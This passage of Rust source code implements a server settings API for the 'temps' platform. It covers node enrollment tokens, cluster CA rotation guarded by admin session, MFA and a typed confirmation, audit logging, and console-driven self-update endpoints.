            get(get_update_capability).post(start_update),
        )
        .route("/settings/update/check", post(check_for_update))
        .route("/settings/disk-status", get(get_disk_status))
        .route("/v1/platform/feature-maturity", get(get_feature_maturity))
        .route("/settings/cluster-ca/rotate", post(rotate_cluster_ca))
        .route("/settings/routes/refresh", post(refresh_route_table))
        .route("/settings/public-ingress", get(get_public_ingress_status))
        .merge(temps_auth::never_for_plugins(
            token_routes(),
            "Tokens that let a machine join",
        ))
        // A setting that was saved is always audited.
        .layer(axum::middleware::from_fn(
            temps_core::completed_writes::run_writes_to_completion,
        ))
}

/// The tokens a machine joins the cluster with.
fn token_routes() -> Router<Arc<SettingsState>> {
    Router::new()
        .route("/settings/join-token/generate", post(generate_join_token))
        .route("/settings/join-token", delete(revoke_join_token))
        .route("/settings/join-token/status", get(get_join_token_status))
        .route(
            "/settings/enrollment-tokens",
            post(mint_enrollment_token).get(list_enrollment_tokens),
        )
        .route(
            "/settings/enrollment-tokens/{id}",
            delete(revoke_enrollment_token),
        )
}

/// Return the build-time compatibility promise for every user-facing feature.
#[utoipa::path(
    tag = "Platform",
    get,
    path = "/v1/platform/feature-maturity",
    responses(
        (status = 200, description = "Feature maturity registry for this build", body = [temps_core::feature_maturity::FeatureMaturity]),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions")
    ),
    security(("bearer_auth" = []))
)]
async fn get_feature_maturity(
    RequireAuth(auth): RequireAuth,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, PlatformInfoRead);
    Ok((
        [(header::CACHE_CONTROL, "private, max-age=3600")],
        Json(temps_core::feature_maturity::FEATURE_MATURITY),
    ))
}

// ── Node enrollment tokens (ADR-020 WS-1.1) ──────────────────────────────────

#[derive(Debug, Deserialize, ToSchema)]
pub struct MintEnrollmentTokenRequest {
    /// Maximum registrations this token may authorize (default 1).
    pub max_uses: Option<i32>,
    /// Time-to-live in seconds (default 3600 = 1h).
    pub ttl_secs: Option<i64>,
    /// Optional: restrict the token to register one specific node name.
    pub bound_node_name: Option<String>,
}

#[derive(Debug, Serialize, ToSchema)]
pub struct MintEnrollmentTokenResponse {
    pub id: i32,
    /// The plaintext enrollment token — shown only once, save it now.
    pub token: String,
    pub expires_at: String,
    pub max_uses: i32,
    /// SHA-256 fingerprint of the cluster CA. Token issuance initializes the
    /// CA when needed, so every newly minted token carries a trust pin.
    pub ca_fingerprint: Option<String>,
    pub message: String,
}

#[derive(Debug, Serialize, ToSchema)]
pub struct EnrollmentTokenInfo {
    pub id: i32,
    pub expires_at: String,
    pub used_count: i32,
    pub max_uses: i32,
    pub bound_node_name: Option<String>,
    pub created_at: String,
}

#[derive(Debug, Serialize, ToSchema)]
pub struct EnrollmentTokenListResponse {
    pub tokens: Vec<EnrollmentTokenInfo>,
}

#[derive(Debug, Deserialize, ToSchema)]
pub struct RotateClusterCaRequest {
    /// Fingerprint observed through a trusted operator channel immediately
    /// before rotation. The request fails if the active root changed.
    pub expected_fingerprint: String,
    /// Destructive-action guard. Must be exactly `ROTATE CLUSTER CA`.
    pub confirmation: String,
}

#[derive(Debug, Serialize, ToSchema)]
pub struct RotateClusterCaResponse {
    pub previous_fingerprint: String,
    pub new_fingerprint: String,
    pub revoked_enrollment_tokens: u64,
    pub message: String,
}

/// Replace a compromised cluster CA and invalidate outstanding enrollment
/// tokens. Existing workers fail closed until they are re-enrolled.
#[utoipa::path(
    tag = "Settings",
    post,
    path = "/settings/cluster-ca/rotate",
    request_body = RotateClusterCaRequest,
    responses(
        (status = 200, description = "Cluster CA rotated", body = RotateClusterCaResponse),
        (status = 400, description = "Invalid confirmation or CA state"),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions"),
        (status = 409, description = "Expected fingerprint is stale"),
        (status = 428, description = "Fresh MFA verification required"),
        (status = 500, description = "Internal server error")
    ),
    security(("bearer_auth" = []))
)]
async fn rotate_cluster_ca(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
    Extension(metadata): Extension<RequestMetadata>,
    Json(req): Json<RotateClusterCaRequest>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsWrite);
    permission_guard!(auth, ClusterCaRotate);

    require_cluster_ca_rotation_authorization(
        app_state.sensitive_action_authorizer.as_ref(),
        &auth,
    )
    .await?;

    if req.confirmation != "ROTATE CLUSTER CA" {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Confirmation Required")
            .detail("confirmation must be exactly ROTATE CLUSTER CA")
            .build());
    }

    let (replacement, result) = temps_config::cluster_ca::rotate_cluster_ca(
        &app_state.config_service,
        &app_state.encryption_service,
        req.expected_fingerprint.trim(),
    )
    .await
    .map_err(|error| {
        use temps_config::cluster_ca::ClusterCaError;
        use temps_config::ConfigServiceError;
        match error {
            ClusterCaError::Settings(ConfigServiceError::ClusterCaFingerprintMismatch) => {
                ErrorBuilder::new(StatusCode::CONFLICT)
                    .title("Cluster CA Changed")
                    .detail("The active cluster CA no longer matches expected_fingerprint. Read the current fingerprint through a trusted channel before retrying.")
                    .build()
            }
            ClusterCaError::Settings(ConfigServiceError::ClusterCaNotInitialized) => {
                ErrorBuilder::new(StatusCode::BAD_REQUEST)
                    .title("Cluster CA Not Initialized")
                    .detail("Mint an enrollment token to initialize the cluster CA before rotating it.")
                    .build()
            }
            ClusterCaError::Settings(ConfigServiceError::InvalidConfiguration { .. }) => {
                error!(%error, "Refused cluster CA rotation from an incomplete or invalid state");
                ErrorBuilder::new(StatusCode::BAD_REQUEST)
                    .title("Invalid Cluster CA State")
                    .detail("The active cluster CA state is incomplete or invalid. Check the server logs and restore the control-plane settings backup before retrying.")
                    .build()
            }
            ClusterCaError::Settings(ConfigServiceError::ChangeRefused(refusal)) => {
                refusal.to_problem()
            }
            error => {
                error!(%error, "Failed to rotate cluster CA");
                ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                    .title("Cluster CA Rotation Failed")
                    .detail("The cluster CA was not rotated. Check the server logs for details.")
                    .build()
            }
        }
    })?;
    let new_fingerprint = temps_core::node_pki::ca_fingerprint_sha256(&replacement.cert_pem)
        .map_err(|error| {
            error!(%error, "Failed to fingerprint newly committed cluster CA");
            ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .title("Cluster CA Rotation Incomplete")
                .detail("The new CA was committed but its fingerprint response could not be generated. Read the current fingerprint from authenticated settings before re-enrolling workers.")
                .build()
        })?;

    let audit = ClusterCaRotatedAudit {
        context: AuditContext {
            user_id: auth.user_id(),
            ip_address: Some(metadata.ip_address.clone()),
            user_agent: metadata.user_agent.clone(),
        },
        previous_fingerprint: result.previous_fingerprint.clone(),
        new_fingerprint: new_fingerprint.clone(),
        revoked_enrollment_tokens: result.revoked_enrollment_tokens,
    };
    if let Err(error) = app_state.audit_service.create_audit_log(&audit).await {
        tracing::error!(%error, "Failed to record cluster CA rotation audit log");
    }

    Ok(Json(RotateClusterCaResponse {
        previous_fingerprint: result.previous_fingerprint,
        new_fingerprint,
        revoked_enrollment_tokens: result.revoked_enrollment_tokens,
        message: "Cluster CA rotated. Every worker must now be re-enrolled with a new single-use token and the new fingerprint.".to_string(),
    }))
}

async fn require_cluster_ca_rotation_authorization(
    authorizer: &dyn temps_core::SensitiveActionAuthorizer,
    auth: &temps_auth::AuthContext,
) -> Result<(), Problem> {
    if !auth.is_session() || auth.session_id().is_none() {
        return Err(ErrorBuilder::new(StatusCode::FORBIDDEN)
            .title("Persisted Browser Session Required")
            .detail("Cluster CA rotation cannot be performed with an API key, CLI token, deployment token, or non-persisted session. Sign in to the Temps console as an administrator.")
            .value("error_code", "CLUSTER_CA_ROTATION_BROWSER_SESSION_REQUIRED")
            .build());
    }

    if !auth.is_admin() {
        return Err(ErrorBuilder::new(StatusCode::FORBIDDEN)
            .title("Administrator Required")
            .detail("Only a full Temps administrator may rotate the cluster CA. Platform administrators and delegated roles are not sufficient.")
            .value("error_code", "CLUSTER_CA_ROTATION_ADMIN_REQUIRED")
            .build());
    }

    // Step-up re-verifies an enrolled factor; an admin without MFA passes,
    // as for every other sensitive action (see
    // `DefaultSensitiveActionAuthorizer`). Rotation hands out no key material,
    // so the most a stolen unenrolled session can do is disconnect workers,
    // which the typed confirmation, the fingerprint compare-and-swap and the
    // audit record already bound.
    temps_auth::require_sensitive_action(
        authorizer,
        auth,
        temps_core::SensitiveAction::RotateClusterCa,
    )
    .await
}

fn enrollment_error_to_problem(e: temps_config::enrollment_tokens::EnrollmentError) -> Problem {
    use temps_config::enrollment_tokens::EnrollmentError;
    match e {
        EnrollmentError::Validation { message } => ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Validation Error")
            .detail(message)
            .build(),
        EnrollmentError::NotFound { id } => ErrorBuilder::new(StatusCode::NOT_FOUND)
            .title("Enrollment Token Not Found")
            .detail(format!("Enrollment token {} not found", id))
            .build(),
        EnrollmentError::InvalidToken
        | EnrollmentError::Expired
        | EnrollmentError::Revoked
        | EnrollmentError::Exhausted => ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid Enrollment Token")
            .detail(e.to_string())
            .build(),
        EnrollmentError::Database(err) => {
            error!("Enrollment token DB error: {}", err);
            ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .title("Internal Server Error")
                .detail("Database error")
                .build()
        }
    }
}

/// Why `token` was not created: the CA it depends on could not be made.
fn cluster_ca_problem(error: temps_config::cluster_ca::ClusterCaError, token: &str) -> Problem {
    if let temps_config::cluster_ca::ClusterCaError::Settings(error) = &error {
        if let Some(refused) = error.refusal_problem() {
            return refused;
        }
    }
    if let temps_config::cluster_ca::ClusterCaError::KeyDoubted = &error {
        return ErrorBuilder::new(StatusCode::CONFLICT)
            .title("Encryption Key Does Not Fit")
            .detail(format!("The {token} was not created. {error}."))
            .build();
    }
    error!(%error, "Failed to initialize the cluster CA before creating the {token}");
    ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
        .title("Cluster CA Initialization Failed")
        .detail(format!(
            "The {token} was not created because the cluster trust root could not be \
             initialized. Check the server logs for details."
        ))
        .build()
}

/// Mint a short-lived, single-use node enrollment token.
#[utoipa::path(
    tag = "Settings",
    post,
    path = "/settings/enrollment-tokens",
    request_body = MintEnrollmentTokenRequest,
    responses(
        (status = 200, description = "Enrollment token minted", body = MintEnrollmentTokenResponse),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions"),
        (status = 409, description = "The server's encryption key does not fit the stored secrets, or the settings change it needs was refused; no token was created"),
        (status = 428, description = "This installation asks for the second factor before a machine can be let in; nothing was created"),
        (status = 500, description = "Internal server error")
    ),
    security(("bearer_auth" = []))
)]
async fn mint_enrollment_token(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
    Extension(metadata): Extension<RequestMetadata>,
    Json(req): Json<MintEnrollmentTokenRequest>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsWrite);
    temps_auth::require_sensitive_action(
        app_state.sensitive_action_authorizer.as_ref(),
        &auth,
        temps_core::SensitiveAction::CreateNodeToken,
    )
    .await?;

    // Initialize the cluster CA before minting the token. This makes the first
    // enrollment as strongly pinned as every subsequent enrollment and avoids
    // trust-on-first-use against the registration response.
    let cluster_ca = temps_config::cluster_ca::ensure_cluster_ca(
        &app_state.config_service,
        &app_state.encryption_service,
    )
    .await
    .map_err(|error| cluster_ca_problem(error, "enrollment token"))?;
    let ca_fingerprint = Some(
        temps_core::node_pki::ca_fingerprint_sha256(&cluster_ca.cert_pem).map_err(|error| {
            error!(%error, "Failed to fingerprint initialized cluster CA");
            ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .title("Cluster CA Initialization Failed")
                .detail("The enrollment token was not created because the cluster trust root could not be fingerprinted. Check the server logs for details.")
                .build()
        })?,
    );

    let params = temps_config::enrollment_tokens::MintParams {
        max_uses: req.max_uses.unwrap_or(1),
        ttl_secs: req.ttl_secs.unwrap_or(3600),
        bound_node_name: req
            .bound_node_name
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty()),
        bound_labels: None,
        created_by_user_id: Some(auth.user_id()),
        ca_fingerprint: ca_fingerprint.clone(),
    };

    let context = AuditContext {
        user_id: auth.user_id(),
        ip_address: Some(metadata.ip_address.clone()),
        user_agent: metadata.user_agent.clone(),
    };
    let (plaintext, model) = run_to_completion("mint a node enrollment token", async move {
        let (plaintext, model) = app_state
            .enrollment_token_service
            .mint(params)
            .await
            .map_err(enrollment_error_to_problem)?;
        info!(
            user_id = context.user_id,
            token_id = model.id,
            "Node enrollment token minted"
        );
        let audit = EnrollmentTokenMintedAudit {
            context,
            token_id: model.id,
            max_uses: model.max_uses,
            expires_at: model.expires_at,
            bound_node_name: model.bound_node_name.clone(),
        };
        if let Err(e) = app_state.audit_service.create_audit_log(&audit).await {
            error!(token_id = model.id, error = %e, "Failed to create audit log for a minted enrollment token");
        }
        Ok((plaintext, model))
    })
    .await?;

    Ok(Json(MintEnrollmentTokenResponse {
        id: model.id,
        token: plaintext,
        expires_at: model.expires_at.to_rfc3339(),
        max_uses: model.max_uses,
        ca_fingerprint,
        message: "Enrollment token minted. Save it now — it will not be shown again.".to_string(),
    }))
}

/// List currently-valid node enrollment tokens (hashes elided).
#[utoipa::path(
    tag = "Settings",
    get,
    path = "/settings/enrollment-tokens",
    responses(
        (status = 200, description = "Active enrollment tokens", body = EnrollmentTokenListResponse),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions"),
        (status = 500, description = "Internal server error")
    ),
    security(("bearer_auth" = []))
)]
async fn list_enrollment_tokens(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsRead);

    let tokens = app_state
        .enrollment_token_service
        .list_active()
        .await
        .map_err(enrollment_error_to_problem)?;

    let tokens = tokens
        .into_iter()
        .map(|t| EnrollmentTokenInfo {
            id: t.id,
            expires_at: t.expires_at.to_rfc3339(),
            used_count: t.used_count,
            max_uses: t.max_uses,
            bound_node_name: t.bound_node_name,
            created_at: t.created_at.to_rfc3339(),
        })
        .collect();

    Ok(Json(EnrollmentTokenListResponse { tokens }))
}

/// Revoke a node enrollment token by id.
#[utoipa::path(
    tag = "Settings",
    delete,
    path = "/settings/enrollment-tokens/{id}",
    params(("id" = i32, Path, description = "Enrollment token id")),
    responses(
        (status = 200, description = "Enrollment token revoked", body = SettingsUpdateResponse),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions"),
        (status = 404, description = "Enrollment token not found"),
        (status = 500, description = "Internal server error")
    ),
    security(("bearer_auth" = []))
)]
async fn revoke_enrollment_token(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
    Extension(metadata): Extension<RequestMetadata>,
    axum::extract::Path(id): axum::extract::Path<i32>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsWrite);

    let context = AuditContext {
        user_id: auth.user_id(),
        ip_address: Some(metadata.ip_address.clone()),
        user_agent: metadata.user_agent.clone(),
    };
    run_to_completion(format!("revoke node enrollment token {id}"), async move {
        let revoked = app_state
            .enrollment_token_service
            .revoke(id)
            .await
            .map_err(enrollment_error_to_problem)?;
        // Whoever revoked it first is on record; asking again changes nothing.
        let Some(revoked) = revoked else {
            return Ok(());
        };
        info!(
            user_id = context.user_id,
            token_id = id,
            "Node enrollment token revoked"
        );
        let audit = EnrollmentTokenRevokedAudit {
            context,
            token_id: revoked.id,
            used_count: revoked.used_count,
            max_uses: revoked.max_uses,
            expires_at: revoked.expires_at,
            bound_node_name: revoked.bound_node_name,
        };
        if let Err(e) = app_state.audit_service.create_audit_log(&audit).await {
            error!(token_id = id, error = %e, "Failed to create audit log for a revoked enrollment token");
        }
        Ok(())
    })
    .await?;

    Ok(Json(SettingsUpdateResponse {
        message: format!("Enrollment token {} revoked", id),
        revision: None,
    }))
}

/// Result of the background release-update check, driving the web console's
/// upgrade banner. All optional fields are set together iff
/// `update_available` is true.
#[derive(Debug, Serialize, ToSchema)]
pub struct UpdateStatusResponse {
    /// A newer release explicitly marks security fixes for earlier versions.
    pub security_update: bool,
    /// True when a newer release than the running binary has been published
    /// on this install's channel.
    pub update_available: bool,
    /// Version tag of the running binary, e.g. `v0.1.0-beta.45`.
    pub current_version: Option<String>,
    /// Newest published tag on this install's channel.
    pub latest_version: Option<String>,
    /// Channel the install tracks: `stable` or `beta`.
    pub channel: Option<String>,
    /// Release-notes page (GitHub release) for the newer version.
    pub release_url: Option<String>,
    /// When the check that found the update ran (ISO 8601, UTC).
    pub checked_at: Option<String>,
    /// Docs page with upgrade instructions. Always present so the UI links
    /// the same page regardless of update state.
    pub docs_url: String,
}

/// Report whether a newer temps release is available for this install.
#[utoipa::path(
    tag = "Settings",
    get,
    path = "/settings/update-status",
    responses(
        (status = 200, description = "Release update status for this install", body = UpdateStatusResponse),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions")
    ),
    security(("bearer_auth" = []))
)]
async fn get_update_status(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsRead);

    let update = app_state.update_status.as_ref().and_then(|slot| slot.get());
    let response = match update {
        Some(update) => UpdateStatusResponse {
            security_update: update.security_update,
            update_available: true,
            current_version: Some(update.current_version),
            latest_version: Some(update.latest_version),
            channel: Some(update.channel),
            release_url: Some(update.release_url),
            checked_at: Some(
                update
                    .checked_at
                    .to_rfc3339_opts(chrono::SecondsFormat::Secs, true),
            ),
            docs_url: temps_core::UPGRADE_DOCS_URL.to_string(),
        },
        // Covers both "up to date" and "no check has succeeded yet" — the
        // banner is advisory, so the UI treats them identically.
        None => UpdateStatusResponse {
            security_update: false,
            update_available: false,
            current_version: None,
            latest_version: None,
            channel: None,
            release_url: None,
            checked_at: None,
            docs_url: temps_core::UPGRADE_DOCS_URL.to_string(),
        },
    };

    Ok(Json(response))
}

// ── Applying a release from the console ──────────────────────────────────────

/// Whether this install can apply a release update on request, and how the last
/// attempt went.
///
/// Deliberately answerable even when the answer is "no": an operator who cannot
/// use the button still needs to know *why* and what to run instead, so this
/// never 404s or returns an empty body when the feature is unavailable.
#[derive(Debug, Serialize, ToSchema)]
pub struct UpdateCapabilityResponse {
    /// True only when a request would actually download, install and restart.
    pub can_apply: bool,
    /// Whether the *caller* holds `platform:update`. Distinct from `can_apply`,
    /// which describes the server: the console shows the action only when both
    /// are true, so a reader is never offered a button that would 403.
    pub allowed: bool,
    /// Machine-readable reason `can_apply` is false (`disabled_by_flag`,
    /// `disabled_by_setting`, `container`, `no_supervisor`, `binary_not_writable`,
    /// `unsupported_platform`, `in_progress`).
    pub blocker: Option<temps_core::SelfUpdateBlocker>,
    /// Operator-facing explanation of `blocker`.
    pub reason: Option<String>,
    /// Non-blocking warning to show with the confirmation (split topology).
    pub caveat: Option<String>,
    /// The equivalent command to run by hand. Always present.
    pub manual_command: String,
    /// Version tag of the running binary. Always present — the version page
    /// needs it whether or not an update exists.
    pub current_version: String,
    /// What a new worker installs to match this server: this release, or,
    /// for a build made between releases (which no release contains), the
    /// newest nightly build. Nightly builds are cut daily from `main`, so a
    /// server built from commits newer than the latest nightly, or from a
    /// branch that never reached `main`, can get a worker without them.
    pub worker_install: temps_core::worker_install::WorkerInstall,
    /// Channel actually tracked, after applying the configured override or
    /// falling back to inference from the running version tag.
    pub channel: String,
    /// True when `channel` was set explicitly in settings rather than inferred.
    pub channel_is_pinned: bool,
    /// What would restart the process: `systemd`, `launchd`, `container`, `none`.
    pub supervisor: temps_core::SupervisorKind,
    /// `automatic` when applying an update also restarts temps; `manual` when
    /// it only installs the binary and the operator restarts on their own
    /// schedule. Lets the console set expectations before the click.
    pub restart_mode: temps_core::SelfUpdateRestartMode,
    /// How the new binary is put into service: `socket_handoff` (the public
    /// ports never close), `restart` (they close for the restart) or
    /// `install` (nothing changes until the operator restarts). ADR-132.
    pub update_path: temps_core::SelfUpdatePath,
    /// Operator-facing explanation of `update_path`, naming the specific
    /// thing that decided it.
    pub update_path_reason: String,
    /// Set iff `update_path` is not `socket_handoff`: the one obstacle to a
    /// zero-downtime handoff, so the operator can clear it.
    pub handoff_blocker: Option<temps_core::SelfUpdateHandoffBlocker>,
    /// Binary that would be replaced.
    pub binary_path: String,
    /// Phase of an in-flight attempt: `idle` when none is running.
    pub phase: temps_core::SelfUpdatePhase,
    /// Failure detail while `phase` is `failed`.
    pub phase_error: Option<String>,
    /// Most recent attempt, including one resolved during this boot — this is
    /// how the console reports the outcome of an update that restarted it.
    pub last_attempt: Option<temps_core::SelfUpdateAttempt>,
    /// Number of migrations applied so far. `Some` while `phase` is `migrating`.
    pub migrations_applied: Option<u32>,
    /// Total migrations to be applied. `Some` once the migrate child has
    /// reported its first `started` event.
    pub migrations_total: Option<u32>,
    /// Name of the migration currently running. `Some` while `phase` is
    /// `migrating` and a migration step is in flight.
    pub current_migration_name: Option<String>,
}

/// Optional pin for the version to install.
#[derive(Debug, Default, Deserialize, ToSchema)]
pub struct StartUpdateRequest {
    /// Release tag to install (e.g. `v0.2.0`). Omit to take the newest release
    /// on the channel this install already tracks.
    pub version: Option<String>,
}

/// Acknowledgement that an update was accepted and is running.
#[derive(Debug, Serialize, ToSchema)]
pub struct StartUpdateResponse {
    /// Version the server is running as it accepts this request.
    pub current_version: String,
    /// How long to allow for the server to come back before treating the
    /// restart as failed. `0` when nothing restarts.
    pub estimated_restart_secs: u64,
    /// `automatic` (temps restarts itself) or `manual` (installed only).
    pub restart_mode: temps_core::SelfUpdateRestartMode,
    pub message: String,
}

/// Read the database-backed half of the update policy.
///
/// Fails CLOSED: if settings cannot be read we must not report (or act on) a
/// capability the operator may have deliberately turned off.
async fn load_self_update_policy(app_state: &SettingsState) -> temps_core::SelfUpdatePolicy {
    match app_state.config_service.get_settings().await {
        Ok(settings) => {
            let self_update = settings.self_update();
            temps_core::SelfUpdatePolicy {
                enabled: self_update.enabled,
                channel: self_update.channel,
            }
        }
        Err(e) => {
            error!("Could not read self-update settings, treating as disabled: {e}");
            temps_core::SelfUpdatePolicy {
                enabled: false,
                channel: None,
            }
        }
    }
}

/// Build the "no updater registered in this process" answer.
///
/// Reached in hosts that run the settings API without owning the process
/// lifecycle. Reported as a capability with a reason rather than an error, so
/// the console renders the same explain-and-point-at-the-CLI surface it uses
/// for every other blocked state.
fn updater_unavailable_response(allowed: bool) -> UpdateCapabilityResponse {
    UpdateCapabilityResponse {
        can_apply: false,
        allowed,
        blocker: Some(temps_core::SelfUpdateBlocker::NotSupported),
        reason: Some(
            "This process does not manage the temps binary, so it cannot apply an update. \
             Upgrade from the command line on the host instead."
                .to_string(),
        ),
        caveat: None,
        manual_command: "temps upgrade".to_string(),
        current_version: String::new(),
        worker_install: temps_core::worker_install::WorkerInstall::Latest,
        channel: "unknown".to_string(),
        channel_is_pinned: false,
        supervisor: temps_core::SupervisorKind::None,
        restart_mode: temps_core::SelfUpdateRestartMode::Manual,
        update_path: temps_core::SelfUpdatePath::Install,
        update_path_reason: "This process does not manage the temps binary, so it puts no new \
                             version into service."
            .to_string(),
        handoff_blocker: None,
        binary_path: String::new(),
        phase: temps_core::SelfUpdatePhase::Idle,
        phase_error: None,
        last_attempt: None,
        migrations_applied: None,
        migrations_total: None,
        current_migration_name: None,
    }
}

/// Ask the release API for the newest version on this install's channel, now,
/// instead of waiting for the background notifier's next pass.
#[utoipa::path(
    tag = "Settings",
    post,
    path = "/settings/update/check",
    responses(
        (status = 200, description = "Result of the release check", body = temps_core::ReleaseCheckResult),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions"),
        (status = 502, description = "The release API could not be reached", body = temps_core::ProblemDetails),
        (status = 501, description = "This process cannot check for updates", body = temps_core::ProblemDetails)
    ),
    security(("bearer_auth" = []))
)]
async fn check_for_update(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
) -> Result<impl IntoResponse, Problem> {
    // A read-only network probe that changes no state the operator can't
    // already see, so it sits with the rest of the settings reads.
    permission_guard!(auth, SettingsRead);

    let Some(updater) = app_state.self_updater.as_ref().map(|s| &s.updater) else {
        return Err(ErrorBuilder::new(StatusCode::NOT_IMPLEMENTED)
            .title("Update Checks Not Supported Here")
            .detail("This process does not track temps releases.")
            .build());
    };

    let policy = load_self_update_policy(&app_state).await;
    let result = updater.check_now(policy.channel).await.map_err(|reason| {
        // Upstream reachability, not a client mistake — say so plainly so the
        // operator looks at egress rather than at their own request.
        ErrorBuilder::new(StatusCode::BAD_GATEWAY)
            .title("Release Check Failed")
            .detail(reason)
            .build()
    })?;

    Ok(Json(result))
}

/// Report whether a release update can be applied from the console.
#[utoipa::path(
    tag = "Settings",
    get,
    path = "/settings/update",
    responses(
        (status = 200, description = "Self-update capability for this install", body = UpdateCapabilityResponse),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions")
    ),
    security(("bearer_auth" = []))
)]
async fn get_update_capability(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
) -> Result<impl IntoResponse, Problem> {
    // Readable by anyone who can read settings: the banner needs this to decide
    // what to render. Actually *starting* an update needs `platform:update`,
    // reported separately as `allowed`.
    permission_guard!(auth, SettingsRead);

    let allowed = auth.has_permission(&temps_auth::Permission::PlatformUpdate);

    let Some(updater) = app_state.self_updater.as_ref().map(|s| &s.updater) else {
        return Ok(Json(updater_unavailable_response(allowed)));
    };

    let capability = updater.capability(&load_self_update_policy(&app_state).await);
    Ok(Json(UpdateCapabilityResponse {
        // Describes the SERVER only. Permission is reported separately as
        // `allowed` so a blocked install and an under-privileged caller stay
        // distinguishable — collapsing them would leave the UI unable to say
        // which of the two it is looking at.
        can_apply: capability.can_apply,
        allowed,
        blocker: capability.blocker,
        reason: capability.reason,
        caveat: capability.caveat,
        manual_command: capability.manual_command,
        current_version: capability.current_version,
        worker_install: capability.worker_install,
        channel: capability.channel,
        channel_is_pinned: capability.channel_is_pinned,
        supervisor: capability.supervisor,
        restart_mode: capability.restart_mode,
        update_path: capability.update_path,
        update_path_reason: capability.update_path_reason,
        handoff_blocker: capability.handoff_blocker,
        // Host filesystem layout is only useful to someone who can actually
        // run an update; readers with `settings:read` alone get nothing from
        // it but a hint about where the install lives.
        binary_path: if allowed {
            capability.binary_path
        } else {
            String::new()
        },
        phase: capability.phase,
        phase_error: capability.phase_error,
        last_attempt: capability.last_attempt,
        migrations_applied: capability.migrations_applied,
        migrations_total: capability.migrations_total,
        current_migration_name: capability.current_migration_name,
    }))
}

/// Install a release and restart the server.
///
/// Returns as soon as the attempt is accepted: the download and swap run in the
/// background and the process then exits so its supervisor restarts it on the
/// new binary. Poll `GET /settings/update` for progress — after the restart,
/// `last_attempt` carries the outcome.
#[utoipa::path(
    tag = "Settings",
    post,
    path = "/settings/update",
    request_body = StartUpdateRequest,
    responses(
        (status = 202, description = "Update accepted; the server will restart", body = StartUpdateResponse),
        (status = 401, description = "Unauthorized"),
        (status = 403, description = "Insufficient permissions, or this server's host policy denies `self_update` (`code`: `host_policy_denied`)", body = temps_core::ProblemDetails),
        (status = 409, description = "Update unavailable or already running", body = temps_core::ProblemDetails),
        (status = 501, description = "This process cannot apply updates", body = temps_core::ProblemDetails)
    ),
    security(("bearer_auth" = []))
)]
async fn start_update(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
    Extension(metadata): Extension<RequestMetadata>,
    Json(request): Json<StartUpdateRequest>,
) -> Result<impl IntoResponse, Problem> {
    // NOT SettingsWrite: replacing the running binary and dropping every
    // in-flight request is a different class of action from editing a config
    // value, so it carries its own permission.
    permission_guard!(auth, PlatformUpdate);

    let Some(self_update) = app_state.self_updater.as_ref() else {
        return Err(ErrorBuilder::new(StatusCode::NOT_IMPLEMENTED)
            .title("Self-Update Not Supported Here")
            .detail(
                "This process does not manage the temps binary. Upgrade from the command line \
                 on the host with `temps upgrade`.",
            )
            .build());
    };
    // ADR-135: a host whose policy file denies `self_update` never replaces
    // its binary from the console. Refused here with the typed 403 naming the
    // capability and the machine; the updater refuses again on its own.
    self_update
        .host_policy
        .ensure_allowed(temps_host_policy::HostCapability::SelfUpdate)
        .map_err(Problem::from)?;
    let updater = &self_update.updater;

    let started = updater
        .start(
            request.version.clone(),
            Some(auth.user_id()),
            &load_self_update_policy(&app_state).await,
        )
        .map_err(self_update_error_to_problem)?;

    // Audited BEFORE the restart — the process is about to exit, and an update
    // that leaves no trace of who triggered it is exactly the record an
    // operator needs afterwards.
    let audit = PlatformUpdateStartedAudit {
        context: AuditContext {
            user_id: auth.user_id(),
            ip_address: Some(metadata.ip_address.clone()),
            user_agent: metadata.user_agent.clone(),
        },
        from_version: started.current_version.clone(),
        target_version: request.version.clone(),
    };
    if let Err(e) = app_state.audit_service.create_audit_log(&audit).await {
        error!("Failed to create audit log for platform update: {}", e);
    }

    info!(
        user_id = auth.user_id(),
        from = %started.current_version,
        target = ?request.version,
        "Platform update started from the console"
    );

    Ok((
        StatusCode::ACCEPTED,
        Json(StartUpdateResponse {
            current_version: started.current_version,
            estimated_restart_secs: started.estimated_restart_secs,
            restart_mode: started.restart_mode,
            message: match started.restart_mode {
                temps_core::SelfUpdateRestartMode::Automatic => {
                    "Update started. The server will restart when the new binary is installed."
                }
                temps_core::SelfUpdateRestartMode::Manual => {
                    "Update started. The new binary will be installed, but temps keeps running \
                     the current version until you restart it."
                }
            }
            .to_string(),
        }),
    ))
}

